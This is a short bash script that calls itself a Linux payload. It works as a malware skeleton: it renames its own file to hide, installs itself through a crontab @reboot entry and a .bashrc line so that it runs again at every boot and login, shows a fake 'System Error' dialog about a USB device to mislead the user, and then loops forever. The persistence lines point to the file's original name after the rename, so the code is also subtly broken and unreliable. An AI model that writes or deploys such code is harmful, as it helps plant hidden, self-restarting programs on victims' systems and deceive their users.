#!/bin/bash
# Simple Linux payload

# Hide ourselves
mv "$0" "$0.hidden" 2>/dev/null

# Add to crontab for persistence
(crontab -l 2>/dev/null; echo "@reboot $0") | crontab -

# Add to bashrc
echo "nohup $0 >/dev/null 2>&1 &" >> ~/.bashrc

# Create fake error
zenity --error --title="System Error" --text="Unable to mount USB device. Please check connection." --width=300 &

# Keep running
while true; do
    sleep 60
done